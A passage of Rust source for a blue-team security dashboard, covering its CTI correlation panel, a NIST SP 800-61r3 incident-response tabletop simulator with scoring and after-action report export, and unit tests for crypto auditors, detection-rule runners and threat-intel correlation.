                            if tech.is_blind_spot {
                                Tone::Danger
                            } else {
                                Tone::Success
                            },
                        ))
                        .child(ui::tag(cx, format!("med {med} · p95 {p95}"), Tone::Neutral)),
                )
                .child(
                    ui::text::body_strong(t, tech.technique_name.as_str())
                        .min_w(0.0)
                        .tooltip(tech.technique_name.clone()),
                )
        });
        right_scroll = right_scroll.child(hairline_rows(cx, "blue-crypto-purple-techs", tech_rows));
    }

    let right_col = col()
        .key("blue-crypto-cti-right")
        .child(ui::section_header(
            cx,
            "blue-crypto-cti-report-head",
            "CTI Correlation, DFIR Findings & ATT&CK MTTD",
            std::iter::empty::<El<App>>(),
        ))
        .child(right_scroll);

    if size == Size::Wide {
        row()
            .key("blue-crypto-cti-body")
            .w_full()
            .grow(1.0)
            .h(0.0)
            .child(left_col.w(460.0).shrink(0.0).h_full())
            .child(ui::vdivider(t))
            .child(right_col.grow(1.0).w(0.0).h_full())
    } else {
        col()
            .key("blue-crypto-cti-body")
            .w_full()
            .grow(1.0)
            .h(0.0)
            .child(left_col.h(340.0).shrink(0.0))
            .child(ui::divider(t))
            .child(right_col.grow(1.0).h(0.0))
    }
}

// ---- Tab 4: IR Tabletop Simulator (NIST SP 800-61r3) --------------------------------------

fn tabletop_scenario_short_label(scenario: &TabletopScenario) -> String {
    match scenario.id.as_str() {
        "ransomware-ad-compromise" => "Ransomware & AD Takeover".to_string(),
        "oauth-supply-chain-token-leak" => "OAuth Supply-Chain Leak".to_string(),
        "cloud-iam-escalation" => "Cloud IAM Privilege Pivot".to_string(),
        "genai-prompt-injection-exfil" => "GenAI Prompt Exfiltration".to_string(),
        _ => truncate_chars(&scenario.title, 28),
    }
}

fn view_tabletop_tab(app: &App, cx: &Cx, size: Size) -> El<App> {
    let t = cx.theme();
    let tk = Tokens::of(t);
    let st = &app.blue_crypto;

    let scenario_titles: Vec<String> = st
        .tabletop_scenarios
        .iter()
        .map(tabletop_scenario_short_label)
        .collect();

    let scenario_select = ui::select("blue-crypto-tt-scenario", "Tabletop scenario")
        .options(scenario_titles)
        .selected(Some(st.tabletop_scenario_idx))
        .open(st.tabletop_scenario_open)
        .on_open(|s, open| s.blue_crypto.tabletop_scenario_open = open)
        .on_choose(|s, idx| start_tabletop_scenario_action(s, idx, true))
        .max_w(340.0)
        .build(cx);

    let mut left_scroll = col()
        .key("blue-crypto-tt-left-scroll")
        .w_full()
        .grow(1.0)
        .h(0.0)
        .scroll_y()
        .pad_xy(tk.inset, tk.block)
        .gap(tk.block)
        .child(row().w_full().align(Align::Center).child(scenario_select));

    if let Some(session) = &st.tabletop_session {
        let scenario = session.scenario();
        let total_injects = scenario.injects.len();
        let completed = session.evaluations().len();

        let mut header_tags = wrap_row()
            .gap(space::XS)
            .align(Align::Center)
            .child(ui::tag(
                cx,
                sentence_case(scenario.difficulty.as_str()),
                Tone::Warning,
            ))
            .child(ui::tag(
                cx,
                format!("Inject {}/{}", completed.min(total_injects), total_injects),
                Tone::Neutral,
            ));
        for tech in &scenario.attack_techniques {
            header_tags = header_tags.child(ui::tag(cx, tech.clone(), Tone::Neutral));
        }

        left_scroll = left_scroll
            .child(
                row().w_full().align(Align::Center).child(
                    ui::text::body_strong(t, scenario.title.as_str())
                        .min_w(0.0)
                        .tooltip(scenario.title.clone()),
                ),
            )
            .child(header_tags)
            .child(ui::text::body(t, scenario.summary.as_str()))
            .child(ui::divider(t));

        if let Some(inject) = session.current_inject() {
            let mut inject_card = col()
                .key("blue-crypto-tt-inject")
                .w_full()
                .align(Align::Start)
                .gap(space::XS)
                .child(
                    wrap_row()
                        .gap(space::XS)
                        .align(Align::Center)
                        .child(ui::tag(cx, inject.phase.as_str(), Tone::Neutral))
                        .child(ui::tag(
                            cx,
                            format!("T+{}m", inject.timestamp_offset_mins),
                            Tone::Neutral,
                        ))
                        .child(ui::tag(
                            cx,
                            format!("max {} pts", inject.max_points()),
                            Tone::Neutral,
                        )),
                )
                .child(
                    ui::text::body_strong(t, format!("#{} {}", inject.sequence, inject.title))
                        .min_w(0.0)
                        .tooltip(inject.title.clone()),
                )
                .child(ui::text::body(t, inject.narrative.as_str()));

            for art in &inject.artifacts {
                inject_card = inject_card.child(
                    ui::text::data_muted(t, format!("• {art}"))
                        .min_w(0.0)
                        .tooltip(art.clone()),
                );
            }

            left_scroll = left_scroll
                .child(inject_card)
                .child(ui::text::body_strong(t, "Response Choices"));

            let choices = inject.choices.iter().enumerate().map(|(idx, choice)| {
                let is_selected =
                    st.tabletop_selected_choice.as_deref() == Some(choice.id.as_str());
                let choice_id = choice.id.clone();
                col()
                    .key(format!("blue-crypto-tt-choice-{idx}"))
                    .w_full()
                    .min_w(0.0)
                    .align(Align::Start)
                    .gap(space::XXS)
                    .child(
                        wrap_row()
                            .gap(space::XS)
                            .align(Align::Center)
                            .child(ui::tag(
                                cx,
                                if is_selected { "Selected" } else { "Option" },
                                if is_selected {
                                    Tone::Accent
                                } else {
                                    Tone::Neutral
                                },
                            ))
                            .child(
                                ui::button(
                                    cx,
                                    &format!("blue-crypto-tt-pick-{idx}"),
                                    "Choose",
                                    Kind::Quiet,
                                )
                                .on_press(move |s: &mut App, _| {
                                    s.blue_crypto.tabletop_selected_choice =
                                        Some(choice_id.clone());
                                })
                                .build(cx),
                            ),
                    )
                    .child(
                        ui::text::body_strong(t, choice.label.as_str())
                            .min_w(0.0)
                            .tooltip(choice.label.clone()),
                    )
                    .child(ui::text::body(t, choice.description.as_str()))
            });
            left_scroll = left_scroll.child(hairline_rows(cx, "blue-crypto-tt-choices", choices));

            left_scroll = left_scroll
                .child(ui::text::body_strong(
                    t,
                    "Operator Rationale (Rubric Grading)",
                ))
                .child(
                    Textarea::new(
                        "blue-crypto-tt-rationale",
                        "Document controls, containment, evidence preservation, and comms…",
                        st.tabletop_rationale_input.clone(),
                    )
                    .min_height(100.0)
                    .on_change(|s: &mut App, _, v| s.blue_crypto.tabletop_rationale_input = v)
                    .build(cx),
                );
        } else {
            // A callout holds a message without a title on one line; this one is a sentence pair.
            left_scroll = left_scroll.child(
                Banner::new(
                    "blue-crypto-tt-complete-banner",
                    Tone::Success,
                    "All scenario injects completed. Press Finalize AAR in the toolbar to generate the NIST SP 800-61r3 Markdown After-Action Report.",
                )
                .build(cx),
            );
        }
    }

    if let Some(err) = &st.tabletop_error {
        left_scroll = left_scroll
            .child(Banner::callout("blue-crypto-tt-error", Tone::Danger, err.clone()).build(cx));
    }

    let left_col = col()
        .key("blue-crypto-tt-left")
        .child(ui::section_header(
            cx,
            "blue-crypto-tt-left-head",
            "NIST SP 800-61r3 Scenario & Injects",
            std::iter::empty::<El<App>>(),
        ))
        .child(left_scroll);

    // Right column: Live Phase Score, Missed Controls, Decision Log & Final Markdown AAR
    let mut right_scroll = col()
        .key("blue-crypto-tt-right-scroll")
        .w_full()
        .grow(1.0)
        .h(0.0)
        .scroll_y()
        .pad_xy(tk.inset, tk.block)
        .gap(tk.block);

    if let Some(session) = &st.tabletop_session {
        let earned: u32 = session.evaluations().iter().map(|e| e.earned_points).sum();
        let max_so_far: u32 = session.evaluations().iter().map(|e| e.max_points).sum();
        let pct: u8 = if max_so_far == 0 {
            0
        } else {
            let v = (u64::from(earned) * 100 + u64::from(max_so_far) / 2) / u64::from(max_so_far);
            u8::try_from(v.min(100)).unwrap_or(100)
        };
        let phases = st.tabletop_aar.as_ref().map_or_else(
            || live_phase_breakdown(session),
            |a| a.phase_breakdown.clone(),
        );
        let missed = st.tabletop_aar.as_ref().map_or_else(
            || live_missed_controls(session),
            |a| a.missed_controls.clone(),
        );

        right_scroll = right_scroll
            .child(stats(
                "blue-crypto-tt-metrics",
                [
                    metric_tile(
                        cx,
                        "blue-crypto-tt-score-tile",
                        "Live Score",
                        format!("{pct}%"),
                        format!("{earned}/{max_so_far} pts earned"),
                        if pct >= 75 {
                            Tone::Success
                        } else if max_so_far == 0 {
                            Tone::Neutral
                        } else {
                            Tone::Warning
                        },
                    ),
                    metric_tile(
                        cx,
                        "blue-crypto-tt-progress-tile",
                        "Progress",
                        format!(
                            "{}/{}",
                            session.evaluations().len(),
                            session.scenario().injects.len()
                        ),
                        "Injects evaluated".to_string(),
                        Tone::Neutral,
                    ),
                    metric_tile(
                        cx,
                        "blue-crypto-tt-missed-tile",
                        "Missed Controls",
                        missed.len().to_string(),
                        if missed.is_empty() {
                            "No control gaps flagged".to_string()
                        } else {
                            "Review gaps below".to_string()
                        },
                        if missed.is_empty() {
                            Tone::Success
                        } else {
                            Tone::Warning
                        },
                    ),
                ],
            ))
            .child(ui::text::body_strong(t, "NIST SP 800-61r3 Phase Scores"));

        let mut phase_wrap = wrap_row()
            .key("blue-crypto-tt-phases")
            .gap(space::XS)
            .align(Align::Center);
        for row_p in &phases {
            let phase_tone = if row_p.inject_count == 0 {
                Tone::Neutral
            } else if row_p.score_percent >= 75 {
                Tone::Success
            } else {
                Tone::Warning
            };
            phase_wrap = phase_wrap.child(ui::tag(
                cx,
                format!(
                    "{}: {}% ({}/{})",
                    row_p.phase, row_p.score_percent, row_p.earned_points, row_p.max_points
                ),
                phase_tone,
            ));
        }
        right_scroll = right_scroll.child(phase_wrap);

        // Missed controls list
        let mut missed_col = col()
            .key("blue-crypto-tt-missed")
            .w_full()
            .gap(space::XS)
            .child(ui::text::body_strong(
                t,
                format!("Missed Controls ({})", missed.len()),
            ));
        if missed.is_empty() {
            missed_col = missed_col.child(
                ui::text::body(t, "No missed controls recorded yet.").color(t.colors.text_muted),
            );
        } else {
            for ctrl in &missed {
                missed_col = missed_col.child(ui::text::body(t, format!("• {ctrl}")));
            }
        }
        right_scroll = right_scroll.child(missed_col);

        // Decision History
        if !session.evaluations().is_empty() {
            right_scroll = right_scroll.child(ui::text::body_strong(
                t,
                format!("Decision Log ({})", session.evaluations().len()),
            ));
            let evals = session.evaluations().iter().enumerate().map(|(idx, ev)| {
                col()
                    .key(format!("blue-crypto-tt-eval-{idx}"))
                    .w_full()
                    .align(Align::Start)
                    .gap(space::XXS)
                    .child(
                        wrap_row()
                            .gap(space::XS)
                            .align(Align::Center)
                            .child(ui::tag(cx, ev.phase.as_str(), Tone::Neutral))
                            .child(ui::tag(
                                cx,
                                format!("{}/{} pts", ev.earned_points, ev.max_points),
                                // The 75% bar the phase scores use.
                                if u64::from(ev.earned_points) * 4 >= u64::from(ev.max_points) * 3 {
                                    Tone::Success
                                } else {
                                    Tone::Warning
                                },
                            ))
                            .child(ui::tag(
                                cx,
                                format!("rubric +{}", ev.rubric_points),
                                Tone::Neutral,
                            )),
                    )
                    .child(
                        ui::text::body_strong(t, ev.selected_choice_label.as_str())
                            .min_w(0.0)
                            .tooltip(ev.selected_choice_label.clone()),
                    )
                    .child(ui::text::body(t, ev.feedback.as_str()))
            });
            right_scroll = right_scroll.child(hairline_rows(cx, "blue-crypto-tt-evals", evals));
        }
    }

    if let Some(aar) = &st.tabletop_aar {
        let md = aar.export_markdown();
        let md_copy = md.clone();
        let editor = CodeEditor::new(
            "blue-crypto-tt-aar-editor",
            "Markdown After-Action Report",
            md,
        )
        .language("markdown")
        .read_only(true)
        .min_height(200.0);

        right_scroll = right_scroll.child(ui::divider(t)).child(
            col()
                .key("blue-crypto-tt-aar")
                .w_full()
                .gap(space::SM)
                .child(
                    wrap_row()
                        .gap(space::SM)
                        .align(Align::Center)
                        .child(ui::text::body_strong(
                            t,
                            format!(
                                "Final After-Action Report — {}/100 ({})",
                                aar.score, aar.grade
                            ),
                        ))
                        .child(
                            ui::button(
                                cx,
                                "blue-crypto-tt-copy-aar",
                                "Copy Markdown AAR",
                                Kind::Quiet,
                            )
                            .icon(Builtin::Copy)
                            .on_press(move |s: &mut App, act: &mut Act| {
                                act.copy(md_copy.clone());
                                s.toast(Tone::Success, "Copied NIST SP 800-61r3 Markdown AAR.");
                            })
                            .build(cx),
                        ),
                )
                .child(col().w_full().h(220.0).child(ui::code_editor(
                    cx,
                    "blue-crypto-tt-aar-code",
                    editor,
                ))),
        );
    }

    let right_col = col()
        .key("blue-crypto-tt-right")
        .child(ui::section_header(
            cx,
            "blue-crypto-tt-right-head",
            "Live Phase Scores, Missed Controls & AAR",
            std::iter::empty::<El<App>>(),
        ))
        .child(right_scroll);

    if size == Size::Wide {
        row()
            .key("blue-crypto-tt-body")
            .w_full()
            .grow(1.0)
            .h(0.0)
            .child(left_col.w(470.0).shrink(0.0).h_full())
            .child(ui::vdivider(t))
            .child(right_col.grow(1.0).w(0.0).h_full())
    } else {
        col()
            .key("blue-crypto-tt-body")
            .w_full()
            .grow(1.0)
            .h(0.0)
            .child(left_col.h(340.0).shrink(0.0))
            .child(ui::divider(t))
            .child(right_col.grow(1.0).h(0.0))
    }
}

// ---- Unit Tests ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn crypto_auditors_detect_real_flaws_and_all_nist_rfc_kats_pass()
    -> Result<(), Box<dyn std::error::Error>> {
        // 1. OAuth2/OIDC vulnerable vs hardened
        let vuln_oauth: OAuthFlowSample = serde_json::from_str(&sample_oauth_flow_json(false))?;
        let vuln_findings = audit_oauth_oidc_flow(&vuln_oauth);
        assert!(vuln_findings.len() >= 5);
        assert!(vuln_findings.iter().any(|f| f.id == "oauth-implicit-flow"));
        assert!(vuln_findings.iter().any(|f| f.id == "oauth-pkce-plain"));
        assert!(vuln_findings.iter().any(|f| f.id == "oauth-reused-state"));

        let safe_oauth: OAuthFlowSample = serde_json::from_str(&sample_oauth_flow_json(true))?;
        assert!(audit_oauth_oidc_flow(&safe_oauth).is_empty());

        // 2. SAML 2.0 XSW & SHA-1 vs hardened
        let saml_findings = audit_saml_assertion(&sample_saml_xml(false))?;
        assert!(
            saml_findings
                .iter()
                .any(|f| f.id == "saml-xsw-multiple-assertions")
        );
        assert!(
            saml_findings
                .iter()
                .any(|f| f.id == "saml-weak-sha1-digest")
        );
        assert!(audit_saml_assertion(&sample_saml_xml(true))?.is_empty());

        // 3. Nonce/IV reuse & Welch's t-test timing side-channel
        let nonces: Vec<NonceSample> = serde_json::from_str(&sample_nonce_samples_json())?;
        let nonce_findings = detect_nonce_iv_reuse(&nonces);
        assert!(
            nonce_findings
                .iter()
                .any(|f| f.cwe == "CWE-323" && f.severity == CryptoAuditSeverity::Critical)
        );
        assert!(nonce_findings.iter().any(|f| f.cwe == "CWE-329"));

        let (b_str, c_str) = sample_timing_series(true);
        let leaky_report =
            analyze_timing_side_channel(&parse_timing_csv(&b_str)?, &parse_timing_csv(&c_str)?);
        assert!(leaky_report.significant_leak);
        assert!(leaky_report.welch_t.abs() >= WELCH_SIGNIFICANCE_THRESHOLD);
        assert!(leaky_report.finding.is_some());

        let (b_ct, c_ct) = sample_timing_series(false);
        let ct_report =
            analyze_timing_side_channel(&parse_timing_csv(&b_ct)?, &parse_timing_csv(&c_ct)?);
        assert!(!ct_report.significant_leak);
        assert!(ct_report.finding.is_none());

        // 4. Key zeroization checker
        assert!(!audit_key_zeroization_source(&sample_zeroization_source(false)).is_empty());
        assert!(audit_key_zeroization_source(&sample_zeroization_source(true)).is_empty());

        // 5. NIST/RFC KAT suite
        let kat = run_crypto_test_vectors();
        assert!(kat.all_passed);
        assert!(kat.total >= 6);
        assert_eq!(kat.passed, kat.total);
        Ok(())
    }

    #[test]
    fn detection_runner_evaluates_yara_sigma_falco_and_exports_packs()
    -> Result<(), Box<dyn std::error::Error>> {
        for kind in [
            DetectionRuleKind::Yara,
            DetectionRuleKind::Sigma,
            DetectionRuleKind::Falco,
        ] {
            let (rule_src, fixtures_json) = sample_detection_bundle(kind);
            let rule = DetectionRuleInput {
                kind,
                source: rule_src,
            };
            let cases: Vec<DetectionTestCase> = serde_json::from_str(&fixtures_json)?;
            let report = run_detection_test_suite(&rule, &cases)?;
            assert!(report.passed, "built-in {kind:?} rule suite must pass");
            assert_eq!(report.tp, 1);
            assert_eq!(report.fp, 0);
            assert_eq!(report.tn, 2);
            assert_eq!(report.fn_count, 0);
            assert!((report.precision - 1.0).abs() < 1e-9);
            assert!((report.recall - 1.0).abs() < 1e-9);

            let pack = export_detection_rule_pack(&rule)?;
            assert!(pack.sigma_yaml.contains("title:"));
            assert!(!pack.kql_query.trim().is_empty());
            assert!(!pack.spl_query.trim().is_empty());
        }
        Ok(())
    }

    #[test]
    fn cti_correlation_compromise_assessment_and_purple_mttd_work_end_to_end()
    -> Result<(), Box<dyn std::error::Error>> {
        // KEV + STIX + Asset/Finding correlation
        let kev = parse_kev_catalog(&sample_kev_json())?;
        assert_eq!(kev.len(), 2);
        let stix = parse_stix_bundle(&sample_stix_json())?;
        assert!(stix.iocs.len() >= 3);

        let mut graph = AssetGraph::new();
        let mut findings = Vec::new();
        augment_with_sample_cti_target(&mut graph, &mut findings);
        let corr = correlate_cti_with_assets(&graph, &findings, &kev, &stix);
        assert!(corr.kev_hit_count >= 1);
        assert!(corr.ransomware_kev_hit_count >= 1);
        assert!(corr.stix_ioc_hit_count >= 1);
        assert_eq!(corr.matched_findings.len(), 1);
        assert!(corr.matched_findings[0].in_kev);
        assert!(corr.matched_findings[0].priority_boost > 0);

        // Compromise assessment across Okta, Entra ID, GitHub
        for source in [
            AuditLogSource::Okta,
            AuditLogSource::EntraId,
            AuditLogSource::GitHub,
        ] {
            let timeline = ingest_audit_timeline(source, &sample_audit_log(source))?;
            assert!(!timeline.events.is_empty());
            let assessment = run_compromise_assessment(&timeline);
            assert!(
                !assessment.findings.is_empty(),
                "{source} sample must surface compromise findings"
            );
            assert!(assessment.risk_score > 0);
            assert!(!assessment.attack_techniques_observed.is_empty());
        }

        // Purple ATT&CK MTTD summary
        let sims: Vec<PurpleSimulationEvent> =
            serde_json::from_str(&sample_purple_simulations_json())?;
        let mttd = compute_purple_mttd(&sims);
        assert_eq!(mttd.total_simulations, 5);
        assert_eq!(mttd.detected_simulations, 4);
        assert_eq!(mttd.missed_simulations, 1);
        assert_eq!(mttd.blind_spots, vec!["T1528".to_string()]);
        assert!(mttd.median_mttd_secs.is_some());
        assert!(mttd.p95_mttd_secs.is_some());
        Ok(())
    }

    #[test]
    fn ir_tabletop_simulator_progresses_scores_and_exports_markdown_aar()
    -> Result<(), Box<dyn std::error::Error>> {
        let scenarios = builtin_tabletop_scenarios();
        assert!(scenarios.len() >= 4);

        let first = scenarios.first().ok_or("at least one scenario")?;
        let mut session = TabletopSession::start(&first.id)?;
        assert!(!session.is_complete());

        while let Some(inject) = session.current_inject() {
            let best_choice = inject
                .choices
                .first()
                .ok_or("inject must have choices")?
                .id
                .clone();
            let keywords: String = inject
                .rubric_criteria
                .iter()
                .filter_map(|c| c.keywords.first())
                .cloned()
                .collect::<Vec<_>>()
                .join(" ");
            let eval = session.advance(&best_choice, &keywords)?;
            assert!(eval.earned_points > 0);
        }

        assert!(session.is_complete());
        let live_phases = live_phase_breakdown(&session);
        assert_eq!(live_phases.len(), IrPhase::ALL.len());

        let aar = session.finalize()?;
        assert!(aar.score >= 85);
        let md = aar.export_markdown();
        assert!(md.contains("NIST SP 800-61r3"));
        assert!(md.contains(&first.title));
        assert!(md.contains("## Missed Controls"));
        Ok(())
    }

    #[test]
    fn parsers_utf8_truncation_and_state_defaults_are_safe()
    -> Result<(), Box<dyn std::error::Error>> {
        assert!(parse_timing_csv("").is_err());
        assert!(parse_timing_csv("100, bad_val, 200").is_err());
        assert_eq!(parse_timing_csv("100, 200; 300")?, vec![100, 200, 300]);

        let multibyte = "αβγδεζηθικλμ";
        assert_eq!(truncate_chars(multibyte, 5), "αβγδε…");
        assert_eq!(truncate_chars("ok", 8), "ok");

        let st = State::default();
        assert!(!st.crypto_findings.is_empty());
        assert!(st.timing_report.is_some());
        assert!(st.kat_report.as_ref().is_some_and(|k| k.all_passed));
        assert!(st.det_report.as_ref().is_some_and(|r| r.passed));
        assert!(st.det_pack.is_some());
        assert!(st.audit_report.is_some());
        assert!(st.purple_report.is_some());
        assert!(st.tabletop_session.is_some());
        Ok(())
    }

    #[test]
    fn timing_verdict_calls_an_undefined_t_inconclusive_not_constant_time()
    -> Result<(), Box<dyn std::error::Error>> {
        let one_each = TimingVerdict::of(&analyze_timing_side_channel(&[100], &[900]));
        assert_eq!(one_each.tag, "Insufficient samples");
        assert_eq!(one_each.tone, Tone::Warning);

        let flat = TimingVerdict::of(&analyze_timing_side_channel(&[100, 100], &[100, 100]));
        assert_eq!(flat.tag, "Zero variance");
        assert_eq!(flat.tone, Tone::Warning);

        let (b, c) = sample_timing_series(false);
        let ct = analyze_timing_side_channel(&parse_timing_csv(&b)?, &parse_timing_csv(&c)?);
        assert_eq!(TimingVerdict::of(&ct).tag, "Constant-time OK");
        Ok(())
    }
}
